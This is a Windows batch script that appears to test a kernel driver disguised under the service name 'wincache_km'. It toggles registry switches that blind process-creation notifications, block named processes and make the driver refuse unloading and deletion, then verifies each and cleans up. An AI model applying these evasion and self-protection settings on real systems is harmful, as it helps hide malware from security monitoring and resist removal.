@echo off
cd /d C:\UmbraLab\km
echo.
echo  [6] BlindOn + SelfProtect: notify mask zeroed, unload refused, service key locked
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v DevOn /t REG_DWORD /d 1 /f >nul
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v BlockProcs /t REG_MULTI_SZ /d wincache_dummy.exe /f >nul
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v BlindOn /t REG_DWORD /d 1 /f >nul
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v SelfProtect /t REG_DWORD /d 1 /f >nul
timeout /t 2 >nul
kmprobe.exe | findstr /i "KM_STATUS"
echo.
echo  sc stop with SelfProtect=1 (expect 1052)
sc stop wincache_km
echo  reg delete with SelfProtect=1 (expect access denied)
reg delete HKLM\SYSTEM\CurrentControlSet\Services\wincache_km /f
echo.
echo  dummy with BlindOn=1: the notify routine is not called, so the block does not fire
start "" wincache_dummy.exe
timeout /t 1 >nul
tasklist /fi "imagename eq wincache_dummy.exe" | findstr /i "wincache_dummy"
taskkill /f /im wincache_dummy.exe >nul 2>&1
echo.
echo  BlindOn=0: BlockProcs fires again (the start below is refused)
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v BlindOn /t REG_DWORD /d 0 /f >nul
timeout /t 2 >nul
start "" wincache_dummy.exe
kmprobe.exe | findstr /i "KM_STATUS"
echo.
echo  State=0: unload routine restored, then stop + delete
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v State /t REG_DWORD /d 0 /f >nul
timeout /t 2 >nul
sc stop wincache_km
sc delete wincache_km
echo  done
